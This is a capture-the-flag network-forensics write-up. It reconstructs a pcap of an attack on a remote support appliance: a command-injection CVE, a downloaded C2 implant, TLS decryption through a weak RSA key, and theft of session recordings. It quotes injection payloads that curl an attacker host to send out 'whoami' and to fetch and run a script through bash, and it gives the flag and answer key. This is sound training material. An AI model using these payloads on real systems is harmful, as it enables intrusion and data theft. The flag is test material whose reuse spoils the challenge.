# stolen-session

## Category
Forensics (network / pcap)

## Summary
`rs_dmz.pcap` captures the compromise of an MRL Logistics BeyondTrust-style
Remote Support appliance (`10.30.0.25`, host `support.mrl-logistics.example`).

1. An external operator at `203.0.113.177` scans the appliance with **nmap**
   (`/nmaplowercheck...`, `/HNAP1`, `/evox/about`, ...) and then exploits
   **CVE-2026-1731** — an unauthenticated OS command injection in the
   `thin-scc-wrapper` WebSocket handler. The `remoteVersion` field is fed into a
   bash arithmetic comparison, so a payload shaped like `a[$(cmd)]` runs `cmd`.
   The first injected command was the innermost `whoami` (returned `btsvc`).
2. The appliance is made to download a Python implant (`/s.sh` →
   `https://t0x1cg.github.io:8443/static/update.py`), the **BEAR-C2** agent. It
   beacons over HTTPS to `203.0.113.177:8443` (SNI spoofed to
   `t0x1cg.github.io`), carrying AES-128-CBC encrypted tasks in HTML comments on
   `/news?id=bc2-fb938728` and posting results to `/news/comment`.
3. The C2 listener presents a self-signed 2048-bit RSA certificate whose two
   primes are **almost equal**. Fermat factorisation recovers the private key,
   which lets us decrypt the RSA-key-exchange TLS and read the implant and all
   C2 traffic.
4. Post-exploitation: `id`, `uname -a`, `cat /etc/passwd`, `ls` and `tar` of
   `/var/lib/rs/recordings` (the remote-support **session recordings**, i.e. the
   "stolen sessions"), upload of the archive to the C2, and SSH persistence via
   `authorized_keys` (a key for `serey@vps`).

The incident desk accepts the ten derived answers and returns the flag.

## Key evidence
| Item | Value |
|---|---|
| Attacker / C2 IP | `203.0.113.177` |
| Compromised appliance | `10.30.0.25` |
| Scanner | `nmap` (`/nmaplowercheck1761268412`) |
| CVE | `CVE-2026-1731` |
| First injected command | `whoami` (→ `btsvc`) |
| C2 framework | `BEAR-C2` (build 2.3.7) |
| C2 cipher key (AES-128-CBC) | `cc5ed32bca26fd5f37da585499168144` |
| Users file | `/etc/passwd` |
| Stolen directory | `/var/lib/rs/recordings` (`sess_*.rsr`) |
| Persistence | `T1098.004` (SSH Authorized Keys) |

## Steps
1. `tshark` overview: HTTP on `:8080` (MRL Remote Support) + WebSocket `/nw`,
   plus HTTPS C2 on `:8443` to `203.0.113.177`, and a plain `:8000` stager.
2. WebSocket `hello` frames reveal the exploit:
   `remoteVersion = "a[$(curl -s http://203.0.113.177:8000/p?u=$(whoami))]"`
   and then `a[$(curl -s http://203.0.113.177:8000/s.sh|bash)]`.
3. `s.sh` pulls `/static/update.py` from the TLS listener; the implant is nested
   base64+zlib. Unwrapping it yields the **BEAR-C2** source with
   `CIPHER = "cc5ed32bca26fd5f37da585499168144"` and the `/news` + `/news/comment`
   protocol.
4. Extract the server certificate from the pcap, compute its modulus, and run
   Fermat factorisation — the factors are adjacent, so it succeeds in 0–1
   iterations. Rebuild the RSA private key.
5. Recompute each TLS 1.2 RSA-key-exchange master secret (extended master secret
   is negotiated) and write an NSS keylog; decrypt with
   `tshark -o tls.keylog_file:keys.log` and export HTTP objects.
6. Decrypt the `<!-- bc2:... -->` task comments and the `/news/comment` results
   to recover the whole operator timeline. Replay the ten answers at the
   incident desk to obtain the flag.

## Reproduce
```bash
# artefacts
7z x stolen-session.7z -oextracted      # -> extracted/evidence/rs_dmz.pcap

# end-to-end solve (Fermat -> keylog -> decrypt -> decode -> answer desk)
python3 AICACTF2026/forensics/chall2/solve.py
```
`solve.py` prints each desk answer and finally:

```
[+] FLAG: AICA{b34r_c2_0v3r_cv3_2026_1731_60a989de87}
```

Supporting helper kept for inspection: `extracted/evidence/recover_keys.py`.

## Flag
`AICA{b34r_c2_0v3r_cv3_2026_1731_60a989de87}`
